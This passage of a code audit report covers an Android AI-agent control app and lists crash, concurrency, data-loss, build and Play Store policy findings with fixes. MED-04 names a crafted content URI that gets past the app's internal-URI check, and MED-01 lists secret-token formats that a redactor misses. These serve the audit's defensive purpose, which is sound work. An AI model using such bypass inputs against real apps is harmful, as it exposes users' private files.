  2. `uploadDocumentUriToWorkspace` (`HostControlViewModel.kt:596-623`) buffers up to `25 MiB` into a `ByteArrayOutputStream` + `toByteArray()` (~57 MiB heap spike) instead of streaming via `RequestBody.writeTo(BufferedSink)` (`uploadManagedFileStream` allows `50 MiB` `ByteArray`s).
- **Impact:** Multi-second main-thread Paragraph layout freezes (ANR) when opening large logs/diffs/JSON files, and `OutOfMemoryError` on 192–256 MiB mobile heaps during large file uploads or 40 MiB JSON string decodes.
- **Recommendation:** Cap inline `FileEditorSheet` editing to `<= 256 KB` (with `readOnly = true` + banner when truncated, and line-chunked `LazyColumn` preview for larger files/diffs/tails), stream file uploads directly from `ContentResolver.openInputStream(uri)` in 64 KB chunks inside a replayable `RequestBody`, and lower default `MAX_JSON_RESPONSE_BYTES` for non-media JSON calls.

---

### HIGH Severity — App State Machines, Crash Hazards & Data Integrity

#### [HIGH] APP-01. `ChatsHubViewModel.pruneEmptySessions()` deletes empty sessions from the WRONG bot profile during Bot-First drill-down
- **Location:** `app/src/main/kotlin/app/pixelmark/hylo/ui/chat/ChatsHubViewModel.kt:521-535, 1334-1366, 2003-2010`; `app/src/main/kotlin/app/pixelmark/hylo/ui/chat/ChatsHubScreen.kt:330-347`
- **Category:** Correctness / Destructive Data Loss
- **Evidence:**
  ```kotlin
  // ChatsHubViewModel.kt:1343 — ignores current.focusedBotProfile!
  val res = client.deleteEmptySessions(machine, profile = current.activeProfileName)
  ```
  When drilling into `@coder` in Bot Mode while global `activeProfileName` is `@default`, `fetchAndMergeRoster` queries `countEmptySessions(machine, profile = "coder")` and renders `"Clean (N)"` inside `@coder`'s drill-down header—yet tapping `"Clean (N)"` calls `deleteEmptySessions(machine, profile = "default")`!
- **Impact:** Permanently deletes empty chats belonging to an unintended agent profile.
- **Recommendation:** Resolve `val targetProfile = current.focusedBotProfile ?: current.activeProfileName` in `pruneEmptySessions()`.

#### [HIGH] APP-02. Unfenced async RPC/REST completions mutate state across session, host, and profile switches — and `branchSession` hijacks active navigation
- **Location:**
  - `app/src/main/kotlin/app/pixelmark/hylo/ui/chat/ChatThreadViewModel.kt:649-654, 726-731, 1383-1389, 1509-1515, 1806-1814, 1894-1903, 3628, 3705-3959, 3992-4034`
  - `app/src/main/kotlin/app/pixelmark/hylo/ui/routines/RoutinesViewModel.kt:229-241, 319-372, 898-1409`
  - `app/src/main/kotlin/app/pixelmark/hylo/ui/host/HostControlViewModel.kt:217-249, 416-480, 675-742, 1546-1809`
  - `app/src/main/kotlin/app/pixelmark/hylo/ui/agents/AgentsStudioViewModel.kt:1624-1632, 2531-2561, 2628-2757, 3458-3587`
- **Category:** Concurrency & State Isolation
- **Evidence:**
  1. In `ChatThreadViewModel`, `openCreatedSession` / `openExistingSession` do not cancel `attachmentUploadJobs` or 11 untracked session-action coroutines: `branchSession` (`lines 3817-3828`) calls `openExistingSession(branchId)` unconditionally on completion (hijacking navigation away from Session B!), `compressSession` / `restoreCheckpoint` trigger follow-up RPCs on `workingState.value` (Session B), and 11 `catch` blocks write `statusNotice` and clear spinners on `workingState` without checking `matchesSession(machineId, sid)`.
  2. `RoutinesViewModel` refresh/detail loaders, `HostControlViewModel` workspace/git/browser/config/ops loaders (plus profile-switch cleanup missing `actionPollJob`, `git*`, `liveProcessOutputs`, `activeOpsAction`), and `AgentsStudioViewModel` mutation coroutines (`assignModel`, `saveFallbackProviders`, `saveMoaConfig`, `createRoom`, `startMcpOAuthPolling`) write into `_state` / `working` without verifying `(machineId, profileName)` epoch equality.
- **Impact:** Cross-session and cross-host data contamination, phantom error notices/dialogs on the wrong chat or profile, and unexpected screen jumps when slow RPCs resolve.
- **Recommendation:** Scope per-session coroutines in `ChatThreadViewModel` to a child `sessionScope` cancelled on every session/host/profile transition, and gate all ViewModel state updates across `ChatThreadViewModel`, `RoutinesViewModel`, `HostControlViewModel`, and `AgentsStudioViewModel` with a monotonic `coordinateEpoch` check.

#### [HIGH] APP-03. Backing out of Onboarding overlay (`"Add machine"` / `"Reconnect"`) leaks `127.0.0.1` `LoopbackPkceServer` socket and Nous Portal wake jobs that silently overwrite `primaryMachine`
- **Location:** `app/src/main/kotlin/app/pixelmark/hylo/MainActivity.kt:213-260`; `app/src/main/kotlin/app/pixelmark/hylo/ui/onboarding/OnboardingViewModel.kt:195-248, 307-416`
- **Category:** Lifecycle / Resource Leak & State Corruption
- **Evidence:** `onboardingViewModel` is Activity-scoped (`MainActivity.kt:214`). Dismissing the Onboarding overlay via system Back (`MainActivity.kt:246`) or the TopAppBar back button (`line 254`) calls only `studioDeckViewModel::dismissOnboardingOverlay` without invoking `cancelActivePkce()` or `cancelNousPortalSignIn()`.
- **Impact:** `LoopbackPkceServer` remains bound on `127.0.0.1:<port>` in the background, and an in-flight `activeCloudConnectJob` (`OnboardingViewModel.kt:381`) that finishes waking a Nous Cloud Agent after the user backed out calls `persistMachineAndConnect`, **silently overwriting the user's active `primaryMachine` and reconnecting `GatewaySessionEngine` to the abandoned host**.
- **Recommendation:** Add `onboardingViewModel.abortOverlayFlows()` cancelling active PKCE, device-code polling, and cloud-agent wake jobs, and invoke it whenever the onboarding overlay is dismissed.

#### [HIGH] APP-04. `LazyColumn` duplicate-key crash hazards (`IllegalArgumentException`) in `ChatThreadScreen` history pagination and multi-profile `Routines` / `Inbox`
- **Location:** `app/src/main/kotlin/app/pixelmark/hylo/ui/chat/ChatThreadViewModel.kt:985-1015, 2238, 2678-2685`; `app/src/main/kotlin/app/pixelmark/hylo/ui/routines/CronRoutinesPane.kt:550, 580, 1480, 1873`; `app/src/main/kotlin/app/pixelmark/hylo/ui/routines/EventTriggersSheet.kt:892`
- **Category:** Crash Resilience (Compose `LazyColumn` Keys)
- **Evidence:**
  1. **`CronInboxPane` (`CronRoutinesPane.kt:1873`):** `key = { it.sessionId.ifBlank { "${it.jobId}_${it.deliveredAt}" } }` crashes immediately whenever two scheduled routine runs deliver into the same canonical teammate `sessionId`!
  2. **Multi-profile `CronRoutinesPane` (`lines 550, 580`):** Fetches `profile = "all"` (`RoutinesViewModel.kt:326, 378`) yet keys triggers/jobs as `"trigger_${trigger.id.ifBlank { trigger.name }}"` / `"cron_${job.id.ifBlank { job.name }}"` **without `effectiveProfile`** (even though line `552` scopes `RoutineNotificationKey` by `trigger.effectiveProfile`).
  3. **`ChatThreadViewModel.loadOlderTranscript` (`lines 985-1009`) & `MessageStart` (`line 2681`):** `loadOlderTranscript` only deduplicates `TimelineItem.UserMessage.rowId` (duplicating overlapping `AssistantTurn` and `CompactionDivider` items) and uses `"hist_${cursor.hashCode()}"` without `uniqueItemKey`; `MessageStart` constructs `"user_start_${envelope.seq}"` without `uniqueItemKey` (colliding if `seq` resets across a new `replay_epoch`).
- **Impact:** Deterministic `IllegalArgumentException: Key "..." was already used` Compose crashes when opening `Routines > Inbox`, viewing multi-profile routines, or paging overlapping chat history.
- **Recommendation:** Include `effectiveProfile` and unique fallback indices in all `Routines`/`Inbox`/`Runs`/`Deliveries` keys (`"inbox_${item.jobId}_${item.sessionId}_${item.deliveredAt}#$idx"`), track source `rowId` ranges across all `TimelineItem` variants in `ChatThreadViewModel`, and pass every synthesized timeline `itemKey` through `uniqueItemKey(...)`.

#### [HIGH] APP-05. `ChatsHubViewModel` permanent pin latch, cross-machine `transientState` bleed, and incomplete host-deletion cleanup (`removeMachine` leaves Living Brief widget data)
- **Location:** `app/src/main/kotlin/app/pixelmark/hylo/ui/chat/ChatsHubViewModel.kt:75-103, 515-545, 791-817, 2178-2181`; `app/src/main/kotlin/app/pixelmark/hylo/ui/shell/StudioDeckViewModel.kt:231-247`; `app/src/main/kotlin/app/pixelmark/hylo/system/widget/HyloWidgets.kt:50-77, 198-205`
- **Category:** Data Integrity & Privacy Hygiene
- **Evidence:**
  1. **Permanent pin latch (`ChatsHubViewModel.kt:2178-2181`):** `val resolvedPinned = (liveRow?.pinned == true) || (storedRow?.pinned == true) || (existing?.isPinned == true)` — once `existing.isPinned` is `true` in Room, remote unpins (`pinned = false`) can never clear it.
  2. **Cross-machine `transientState` bleed:** Switching `primaryMachine` does not reset `selectedSessionKeys`, `isSelectionMode`, `focusedBotProfile`, `nextCursor`, `emptySessionsCount`, `remoteSearchResults`, or `unreadInboxCountByProfile`.
  3. **Orphaned host data on `removeMachine` (`StudioDeckViewModel.kt:231-247`):** Removing a paired host purges Keystore + Room, **but** leaves `pinnedTodayBoardId`, `cachedLivingBriefJson`, `chatDisplayOverrides`, and `routineAlertOverrides` in DataStore, leaves `WidgetInboxCache` SharedPreferences intact, leaves watermarks in `GatewaySessionEngine` / `HyloLiveUpdateManager`, and never refreshes Home Widgets—so **`HyloLivingBriefWidgetProvider` keeps displaying the deleted host's cached KPIs/checklists on the home screen even after all hosts are removed**.
- **Recommendation:** Use `liveRow?.pinned ?: storedRow?.pinned ?: existing?.isPinned ?: false`; reset `transientState` on `machineId` transitions; and make `removeMachine` purge DataStore pins/snapshots/overrides, `WidgetInboxCache`, in-memory watermarks, and trigger `HyloWidgetUpdater.refreshAllWidgetsAsync(context)`.

#### [HIGH] APP-06. Git Commit and Kanban Comment clear user input synchronously before network success
- **Location:** `app/src/main/kotlin/app/pixelmark/hylo/ui/host/WorkspaceFilesGitPane.kt:857-873`; `app/src/main/kotlin/app/pixelmark/hylo/ui/routines/KanbanBoardPane.kt:1129-1135`
- **Category:** UX Reliability / User Data Loss
- **Evidence:** `viewModel.commitGit(commitMessage, push = false); commitMessage = ""` and `onAddComment(text); commentDraft = ""` wipe drafts immediately before the async HTTP call completes (and `Commit` is clickable even when `status.staged == 0`). Any pre-commit hook failure, network drop, or push rejection destroys the user's message.
- **Recommendation:** Clear `commitMessage` and `commentDraft` only inside an `onSuccess` callback after the REST mutation succeeds, and gate `Commit` / `Commit & Push` on `status.staged > 0 && !uiState.isBusy`.

---

### HIGH Severity — Android 16 System, Build/R8 & Play Store Readiness

#### [HIGH] SYS-01. Google Play Store rejection hazard on `FOREGROUND_SERVICE_REMOTE_MESSAGING` (`HyloTeammateKeepAliveService`)
- **Location:** `app/src/main/AndroidManifest.xml:8, 125-128`; `app/src/main/kotlin/app/pixelmark/hylo/system/sync/HyloTeammateKeepAliveService.kt:53-71`; `docs/play-store/PLAY_STORE_SUBMISSION.md:27-28, 99-110`
- **Category:** Play Store Policy Compliance
- **Evidence:** Declares `android.permission.FOREGROUND_SERVICE_REMOTE_MESSAGING` and `foregroundServiceType="remoteMessaging"` for an indefinite `START_STICKY` background WebSocket (`"Keep teammate alerts live"`) in a `Productivity`/`Tools` AI control-plane app.
- **Impact:** Google Play's Android 14+ Foreground Service policy strictly limits `remoteMessaging` to **human-to-human text messaging transfer across devices** and routinely rejects `Productivity`/`Tools` AI companions using `remoteMessaging` to keep 24/7 background sockets open for server/automation alerts.
- **Recommendation:** Split `play` and `foss` (`github`) product flavors in `app/build.gradle.kts` so direct GitHub releases retain `HyloTeammateKeepAliveService`, while the Play Store `.aab` strips `FOREGROUND_SERVICE_REMOTE_MESSAGING` via flavor manifests (using bounded `shortService` `<= 3 min` for finishing active user-initiated turns plus WorkManager periodic sync / optional push relay).

#### [HIGH] SYS-02. Cold-start inline `Approve once`, `Deny`, and `Clarify` notification actions silently drop user responses
- **Location:** `app/src/main/kotlin/app/pixelmark/hylo/system/intent/HyloSystemIntents.kt:245-271`; `app/src/main/kotlin/app/pixelmark/hylo/system/notifications/HyloNotificationActionReceiver.kt:67-160`
- **Category:** Android Lifecycle & Notification Reliability
- **Evidence:**
  1. `notificationApprovalIntent` and `notificationClarifyReplyIntent` omit `EXTRA_MACHINE_ID`, `EXTRA_PROFILE_NAME`, and `EXTRA_SESSION_ID`, so `targetMachineId` in `HyloNotificationActionReceiver` (`lines 111, 146`) is always `null`.
  2. When Android reclaims Hylo's cached process before the user taps an inline action, `GatewaySessionEngine.perMachineWatermarks` is empty in the fresh process. Canonical prompts (`approval.request` / `clarify.request`) live per-session (`session.resume.prompts`), not in top-level `client.hello.open_requests`, so `ensureConnectedForColdStart` times out after 1,500 ms waiting for `expectedRequestId` in `pendingServerRequests` and silently returns `false`.
- **Recommendation:** Include `machineId`, `profileName`, and `sessionId` in both intent builders, and in `ensureConnectedForColdStart` hydrate `(targetMachineId, sessionId, profileName)` via `session.resume` when `expectedRequestId` is absent after socket handshake.

#### [HIGH] SYS-03. `HyloBackgroundSyncWorker` never awaits `GatewaySessionEngine.connect()` (making disconnected `inbox.list` sync dead code) while leaking an open background WebSocket
- **Location:** `app/src/main/kotlin/app/pixelmark/hylo/system/sync/HyloBackgroundSyncWorker.kt:99-126, 163-168`
- **Category:** Android Background Execution & Battery Drain
- **Evidence:**
  `ensureConnected(engine, machine)` calls async `engine.connect(...)` (which transitions `connectionState` to `Connecting` and launches on `engineScope`), and the very next line (`line 104`) checks `if (engine.connectionState.value is ConnectionStatus.Connected)`—which is **always `false`** on any background wake from `Disconnected`. Meanwhile, `performSync` never disconnects `engine` in `finally`, leaving `GatewaySessionEngine`'s 25-second ping/reconnect loop running indefinitely even when `keepTeammateAlertsLiveEnabled == false`.
- **Recommendation:** Record `val openedForSync = engine.connectionState.value is ConnectionStatus.Disconnected`, await `Connected` / `ReauthRequired` with `withTimeoutOrNull(8_000L)` before querying `INBOX_LIST`, verify `engine.activeMachineId.value == machine.machineId`, and call `engine.disconnect()` in `finally` whenever `openedForSync && !prefs.keepTeammateAlertsLiveEnabled && !appInForeground`.

#### [HIGH] SYS-04. Root `build.gradle.kts` disables `check*AarMetadata` while `-dontwarn androidx.**` blinds R8 `8.13.2` (`compileSdk = 36`) to API 37 symbols in Compose `1.13.1` / Material3 `1.5.0` / Core `1.19.0`
- **Location:** `build.gradle.kts:13-26`; `gradle.properties:5`; `gradle/libs.versions.toml:2-6`; `app/build.gradle.kts:27`
- **Category:** Build Toolchain & Release R8 Safety
- **Evidence:** `composeBom = "2026.12.00"` (`compose 1.13.1`, `material3 1.5.0`, transitive `core-ktx 1.19.0`) requires `minCompileSdk = 37` and `minAgp = 9.1.0`. Clearing `check*AarMetadata` actions in `:app`, `:core:designsystem`, and `:core:genui` while compiling against `android-36/android.jar` under AGP/R8 `8.13.2` (whose default `proguard-android-optimize.txt` injects `-dontwarn androidx.**`) means R8's API modeler (`<= 36`) cannot model or outline API 37 platform references during class merging/inlining, and disables *all* AAR metadata safety checks across those 3 modules.
- **Recommendation:** Upgrade the build toolchain to `compileSdk = 37`, `agp = "9.1.x"`, and `hilt = "2.59+"` and remove both the `check*AarMetadata` `actions.clear()` override and `android.experimental.disableCompileSdkChecks=true` (or pin Compose/Material3/Core to artifacts targeting `minCompileSdk <= 36`).

---

### MEDIUM Severity

- **[MEDIUM] MED-01 (`BrowserRecordRedactor` scrubbing bypasses — `BrowserRecordModels.kt:153-273`):** Checks `autocompleteNorm in SENSITIVE_AUTOCOMPLETE` via whole-string equality instead of splitting space-separated WHATWG HTML tokens (`"section-login current-password"`, `"billing cc-number"`), leaves `visibleText`/`accessibleName`/`urlPattern` query tokens unredacted, trusts remote `step.redactedPlaceholder` without matching `PLACEHOLDER_REGEX`, and misses `sk_live_...`, `AIza...`, `xox[baprs]-...`, `glpat-...`, `hf_...`, `npm_...`, PEM keys, and SSNs.
- **[MEDIUM] MED-02 (Non-atomic `CredentialVault` read-modify-write helpers — `CredentialVault.kt:85-164`, `KeystoreCredentialVault.kt:127-146`):** `saveNousPortalCredentials`, `updateNousPortalOrg`, `saveCloudAgentPass`, and `saveNativeTokens` read `getCredentials` outside the vault's `Mutex`, allowing concurrent org/header updates to overwrite a freshly rotated single-use Nous refresh token and trigger terminal `refresh_token_reused`. Add an atomic `updateCredentials(machineId) { ... }` inside `mutateLocked`.
- **[MEDIUM] MED-03 (Unbounded third-party image download streams & `GatewayMediaLoader` base64 heap copies — `HardenedCoilImageLoader.kt:40-52`, `ChatLinkPreviews.kt:343-364`, `GatewayMediaLoader.kt:234-260`):** `publicOnlyClient` and `previewClient` have `callTimeout = 0` and no response body byte cap on image fetches; `GatewayMediaLoader.decodeImageDataUrl` runs full-string `DATA_URL_REGEX.matchEntire` on up to 34 MiB base64 strings (~140+ MiB peak heap per image). Add `callTimeout(15s)` + a 15 MiB streaming `ForwardingSource` cap and slice `;base64,` without full-string regex capture.
- **[MEDIUM] MED-04 (`AndroidFileAttachmentReader` misses `<userId>@` authority prefix — `FileAttachmentSupport.kt:129-137`):** Unlike `HyloSystemIntents.kt:540` (`substringAfterLast('@')`), `AndroidFileAttachmentReader.read` compares raw `uri.authority`, allowing `content://0@app.pixelmark.hylo.fileprovider/...` to bypass the internal-URI check. Share a single `isSafeExternalContentUri` helper.
- **[MEDIUM] MED-05 (Stale `PendingServerRequest` cards across non-`client.hello` reconnects & deleted sessions — `GatewaySessionEngine.kt:1078-1108, 1255-1340`):** Legacy capability fallback never prunes pre-disconnect `srq-*` cards, and `applyClientHelloReplay` retains cached `CanonicalControl` cards when a background session reports `error == "not_found"`.
- **[MEDIUM] MED-06 (`putProfilePinnedBoard` dead branch & `JsonNull` stringification — `HermesGatewayWave3RestExtensions.kt:1056-1081`):** Both branches of `if (detailText.contains("-32601"))` return `Result.success(false)` ("unsupported"), swallowing genuine HTTP 200 `{"ok": false}` errors; `(responseObj["detail"] as? JsonPrimitive)?.content` also turns `JsonNull` into `"null"` (use `.contentOrNull`).
- **[MEDIUM] MED-07 (`buildApiPath` throws unchecked `IllegalArgumentException` — `HermesGatewayRestClient.kt:629-656`):** 40+ REST methods call `buildApiPath` outside `executeAuthenticatedJson`; invalid dynamic segments (`""`, `"."`, `".."`, `"a/b"`) throw `IllegalArgumentException` instead of `GatewayNetworkException(HttpStatus(400, ...))`, bypassing ViewModel network `catch` blocks.
- **[MEDIUM] MED-08 (`GenUiBoardRepository` stale `target` closure & `GenUiBoardStateHolder` multi-checklist clobber — `GenUiBoardRepository.kt:183-200, 581-599`, `GenUiBoardStateHolder.kt:96, 126-186`):** `holders.computeIfAbsent` permanently captures the initial `target` (`baseUrl` / `allowPrivateCleartext`) for future `PUT /state` writes and never evicts inactive boards; `remoteStateMirror` (`if (!containsKey(k))`) never updates untouched checklists on `forceRefresh`, overwriting remote `v2` ticks back to `v1` when another checklist on the board is toggled; `SnapshotStateMap` is mutated off-Main without `Snapshot.withMutableSnapshot`.
- **[MEDIUM] MED-09 (`GenUiChartCanvas` extreme `Double` span overflow -> `Float.NaN` & per-frame `DrawScope` allocations — `GenUiChartCanvas.kt:459-464, 608-619, 714-812, 902`):** `maxV - minV` across `[-1e308, 1e308]` overflows to `Double.POSITIVE_INFINITY` (`> 1e-9`), yielding `Infinity / Infinity = NaN` canvas coordinates; `Path()` and list projections are allocated inside `DrawScope` on every frame.
- **[MEDIUM] MED-10 (`HyloFrostedGlass` dropped final frame at 90/120Hz & `Tiles` / `Simulate` / `Flow` GenUI spec gaps — `HyloFrostedGlass.kt:79-84, 108-125, 163`; `GenUiBlockParser.kt:1882-1886`; `GenUiInteractiveAndPlanBlocks.kt:331-421, 783-945, 1285`):** `notifySourceRecorded` drops `< 16ms` final settled frames without a trailing flush and mutates `overlayDrawTick` during Draw; `parseTiles` maps `"url"` into unrendered `imageUrl` (leaving `"url"` tiles unclickable unless `"href"` is used); `Simulate` ignores `SimViewKind.DOTS`; `Flow` <-> `Steps` lookup misses blocks inside containers; `TableColumnKind.SOURCES` chips ignore `url`.
- **[MEDIUM] MED-11 (Streaming chat main-thread work, triple-nested `SelectionContainer`, missing `LazyColumn` `contentType`s & unused 120Hz `PredictiveBackHandler` state — `MarkdownContent.kt:193-213, 334-416, 781, 1502-1535`; `ChatThreadScreen.kt:740, 861, 1085, 2769-2781`; `StudioDeckShell.kt:191-217`):** Unclosed code blocks, lists, tables, and reference-link messages re-parse full CommonMark + regex `syntaxHighlightCode` on the UI thread on every delta while monolithic `uiState` recomposes `ActiveChatTopBar` and `FloatingComposerDock`; assistant turns nest 2–3 `SelectionContainer`s; all chat `LazyColumn`s omit `contentType`; `StudioDeckShell` collects `chatBackSwipeProgress` on every touch frame without reading it anywhere.
- **[MEDIUM] MED-12 (`PhaseFiveActionRouter` drops cold-start deep links and connects to wrong host on cross-machine `OpenBrowserHandoff` — `PhaseFiveActionRouter.kt:25-93`, `ChatThreadViewModel.kt:412`):** `OpenTeammate` and `OpenLivingBoard` return `true` (consuming and discarding the action!) when `primaryMachineId` or `availableProfiles` haven't loaded yet on cold start; `OpenBrowserHandoff` never calls `deck.switchPrimaryMachine(action.machineId)` and falls back to `primaryMachine`, dialing Host A with Host B's `browserSessionId`.
- **[MEDIUM] MED-13 (`LiveBrowserSheet` traps system Back during handoff, omits `profileName`/`startRecording` on Retry, and hardcodes 1x scroll centroid — `LiveBrowserSheet.kt:181-196, 275-285, 510-519, 835-841, 861-870`):** Disables Android Back completely when `onHandBackToBot != null`, breaks `/api/plugins/hylo-browser/*` routing on `Retry` for non-default profiles, skips `setRecording(false, false)` on dismiss, loses `mobileViewport` sync on rotation, and scrolls at `(0.5, 0.5)` instead of gesture centroid.
- **[MEDIUM] MED-14 (Temp attachment cache leaks & ~135 MB rotated-photo decode peak — `MainActivity.kt:308-325, 456-499`, `ImageAttachmentEncoder.kt:159-204`, `ChatThreadViewModel.kt:762-776`):** `hylo_share_*` files leak when `createNewChat` fails or uploaded drafts are abandoned without sending, and `decodeAndCompressImageBytes` holds `rawBytes` + `decoded` + `oriented` + `scaled` + `outBytes` + `base64` simultaneously (~135 MB/photo × 2 semaphore permits).
- **[MEDIUM] MED-15 (Raw YAML blind overwrite / missing Reload, Group Rooms reconnect gap, `liveProcessOutputs` leak & `repeat(60)` stuck ops state — `ConfigAndEnvPane.kt:2599-2671`, `AgentsStudioViewModel.kt:450-475, 518-524`, `HostControlViewModel.kt:274-294, 1898-1938`):** `RAW_YAML` disables pull-to-refresh with no Reload button and overwrites concurrent schema/fallback edits; Group Rooms skips `refreshActiveRoomIncremental()` on WS reconnect while syncing off-tab with uncapped `activeRoomEvents`; `HostControlViewModel` never evicts terminated PIDs from `liveProcessOutputs` and leaves `activeOpsAction.running = true` forever if `doctor`/`update` exceeds 72s.
- **[MEDIUM] MED-16 (Rotation unmounts `rememberSaveable` sheets via `remember` parent booleans + unconfirmed `Deny` guardrail delete & `Create PR` — `KanbanBoardPane.kt:103-104`, `CronRoutinesPane.kt:121-129`, `ConfigAndEnvPane.kt:239-241, 1904, 2012`, `ApprovalRulesSheet.kt:617-628`, `WorkspaceFilesGitPane.kt:841-845, 993`):** Parent visibility flags (`showCreateTaskSheet`, `editingJob`, `editingTrigger`, `editingDotKey`, etc.) use `remember`, unmounting child `rememberSaveable` drafts on rotation; `StandingRuleCard` deletes `Deny` security rules on a single unconfirmed tap next to `Switch`; `"Create PR"` opens a live GitHub PR on a single unconfirmed tap; Git branches truncate silently at `.take(12)`.
- **[MEDIUM] MED-17 (`HyloTeammateKeepAliveService` `"Turn off"` cold-start race, stays dead after background wakes & Home Widgets vertical clipping / missing `contentDescription`s — `HyloApplication.kt:64-95`, `HyloTeammateKeepAliveService.kt:47-120`, `HyloWidgets.kt:283-573`, `widget_hylo_quick_launcher_info.xml:7,11`, `widget_hylo_recent_chats_info.xml:7`):** `HyloApplication.onCreate()` races with `HyloKeepAliveActionReceiver` on cold-start `"Turn off"` and never reconciles FGS when `MainActivity` enters foreground after a background wake; `Quick Studio` (~182dp content in `minHeight="110dp"`, `targetCellHeight="2"`) and `Recent Chats` (~240dp content in `minHeight="170dp"`) clip their bottom 48dp rows; all 4 widgets omit `setContentDescription` (reading `"Black circle, ..."` and encoding approval vs unread badges solely by color).
- **[MEDIUM] MED-18 (Over-broad R8 `-keep` rules pinning 9,112 seeds & incomplete binary OSS license texts / release doc drift — `app/proguard-rules.pro:11-18`, `THIRD_PARTY_NOTICES.md`, `AboutHyloSubScreen.kt:69-119`, `PLAY_STORE_SUBMISSION.md:1,47`, `PRIVACY.md:21,29-40,54`, `README.md:80`, `docs/ROADMAP.md:6`):** Unconditional `-keep class app.pixelmark.hylo.**$$serializer` and `Companion` rules disable shrinking/obfuscation across all DTOs and Companions; `THIRD_PARTY_NOTICES.md` and `AboutHyloSubScreen.kt` omit full BSD-2-Clause (`CommonMark`), MIT (`MaterialKolor`), and Apache-2.0 copyright/disclaimer texts required for binary distribution; `PLAY_STORE_SUBMISSION.md` (`v1.8.1` / `versionCode 13`), `PRIVACY.md` (`v1.8.0` + omitted GenUI direct public-HTTPS image fetches), `README.md` (lists 2 of 4 widgets), and `ROADMAP.md` (`us.snakepit.hylo`) have drifted from `v1.8.2` (`versionCode 14`).

---

### LOW Severity

- **[LOW] LOW-01 (`CleartextEndpointOkHttp.kt:149-158`):** Set `followSslRedirects(false)` directly inside `enforceCleartextEndpointSecurity` so derived OkHttp clients can never desynchronize `CleartextEnforcingInterceptor`'s `ThreadLocal` across HTTPS -> HTTP redirects.
- **[LOW] LOW-02 (`OnboardingViewModel.kt:206-210, 232-238`):** Validate OAuth device-code `verificationUriComplete` / `verificationUri` as `https://` (`GenUiSafetyFilter.sanitizeHttpUrl(..., httpsOnly = true)`) before launching Custom Tabs.
- **[LOW] LOW-03 (`HyloPreferencesRepository.kt:660-745`):** Bound `setCachedLivingBriefJson` size (`<= 64 KB`) in Preferences DataStore and decode `routineAlertOverrides` resiliently per entry so an unknown future enum token doesn't reset the entire map.
- **[LOW] LOW-04 (`SessionSummaryDao.kt:52-63`):** Escape SQLite `LIKE` wildcards (`\`, `%`, `_`) with `ESCAPE '\'` in `searchActiveRoster`.
- **[LOW] LOW-05 (`FlexibleJsonSerializers.kt:54-63`, `StreamDeltaDeduplicator.kt:32-80`, `HyloLatexMath.kt:688`, `app/proguard-rules.pro:2`):** Check `primitive is JsonNull` instead of `!content.equals("null", ignoreCase = true)` in `FlexibleJsonSerializers`; clear `StreamDeltaDeduplicator` cursor on `MessageComplete`; add an LRU cache to `parseLatexMath` for streaming inline math; add `-keepattributes Signature` to `proguard-rules.pro`.
- **[LOW] LOW-06 (`GenUiSafetyFilter.kt:17-19, 71-78, 113`, `ExpressivePrimitives.kt:274, 1177`):** Avoid splitting UTF-16 surrogate pairs on `cleanDisplayText` truncation and strip `U+061C` / Tag `Cf` chars consistently; gate `AgentPolygonAvatar` morphing on `!LocalHyloCalmerMotion.current` and allocate a fresh `Path()` per `MorphPolygonShape.createOutline`.
- **[LOW] LOW-07 (`ChatsHubViewModel.kt:244, 2255-2266`, `AgentSwitcherSheet.kt:161, 192`, `ServerRequestDeck.kt:618-645`):** Resolve `buildAttentionItems` against unarchived sessions even when `"Archived"` filter is active; use `resolvedName.take(1)` in `AgentSwitcherSheet` monogram; add a single-submit latch on `ApprovalCard` (`Once`/`Deny`), `ClarifyCard`, and `BrowserHandoffCard`.
- **[LOW] LOW-08 (`ConfigAndEnvPane.kt:2673-2700`, `OpsAndAnalyticsPane.kt:450-467`, `AgentsStudioScreen.kt:1168`, `KanbanBoardPane.kt:257`, `StudioDeckViewModel.kt:63`):** Clear `revealedEnvValues` on `Lifecycle.Event.ON_STOP`; wrap `LiveLogsSubPane` in `SelectionContainer`; humanize `AgentShapeId` TalkBack labels (`"COOKIE_9"`); wrap `laneListState.firstVisibleItemIndex` in `derivedStateOf` (`KanbanBoardPane.kt:257` Lint `FrequentlyChangingValue`); remove `@VisibleForTesting` `SavedStateHandle()` default call in production `StudioDeckViewModel` constructor (`Lint VisibleForTests`).
- **[LOW] LOW-09 (`HyloLiveUpdateManager.kt:480-497, 1978, 2161-2165, 2316-2324`, `ConfigAndEnvPane.kt:1423-1437`, `HyloQuickSettingsTileService.kt:38, 71-85`):** Post `.setGroupSummary(true)` notifications for custom notification groups; check `areNotificationsEnabled()` on API 29–32 in `canPostNotifications` and hide API-36 `"Live Updates Settings"` row on API 29–35; don't synthesize orphan snapshots on late `ToolStart`; use `unlockAndRun` + `@string` resources in `HyloQuickSettingsTileService`.
- **[LOW] LOW-10 (`gradle.properties:2`, `gradle/libs.versions.toml:3-4`, `Wave4HostControlPlaneTest.kt:212`, missing `.github/workflows`):** Enable `org.gradle.parallel=true` + `org.gradle.caching=true` (keeping test `maxParallelForks = 1`); align `ksp` (`2.3.15`) with `kotlin` (`2.3.20`); add GitHub Actions CI running unit tests, `lintDebug`, and `assembleRelease`; replace `Thread.sleep` wall-clock polling in 13 test files (which caused a transient 5s timeout flake at `Wave4HostControlPlaneTest.kt:212` under heavy CPU load) with deterministic `StandardTestDispatcher` / `waitUntil` idling.

---

## 4. Dec 15 UX, Ergonomics & Accessibility Review Remediation Ledger

Every finding from [2026-12-15-ux-ergonomics-accessibility-review.md](2026-12-15-ux-ergonomics-accessibility-review.md) (`HEAD` `245f0ee`) was re-audited line-by-line against `v1.8.2` (`HEAD` `09fce82`):

| ID | Dec 15 Finding Summary | `v1.8.2` Status | Exact `v1.8.2` Verification & Remaining Delta |
| :--- | :--- | :---: | :--- |
| **`A1`** | Swipe & long-press session actions lack TalkBack `CustomAccessibilityAction`s | **`PARTIALLY FIXED`** | **Fixed in Classic Mode:** `ChatsHubScreen.kt:1806-1827` (`Pin`/`Unpin`, `Rename`, `Archive`/`Unarchive`, `Delete`) and `1423-1434` (`TeammateQuickChip`).<br>**Still open in Bot Mode:** `BotModeChatsContent.kt:629-634` (`BotTreeHeaderRow`) and `756-761` (`BotTreeSessionRow`) have zero `CustomAccessibilityAction`s. |
| **`A2`** | `GenUiChartCanvas` opaque to screen readers & broken non-pie legend tap | **`FIXED`** | `GenUiChartCanvas.kt:205-225` generates dynamic series/range/latest summaries + `LiveRegionMode.Polite` tooltip (`line 136`); `lines 281-295` restrict `.clickable` + `selected` strictly to `PIE`/`DONUT` slices. |
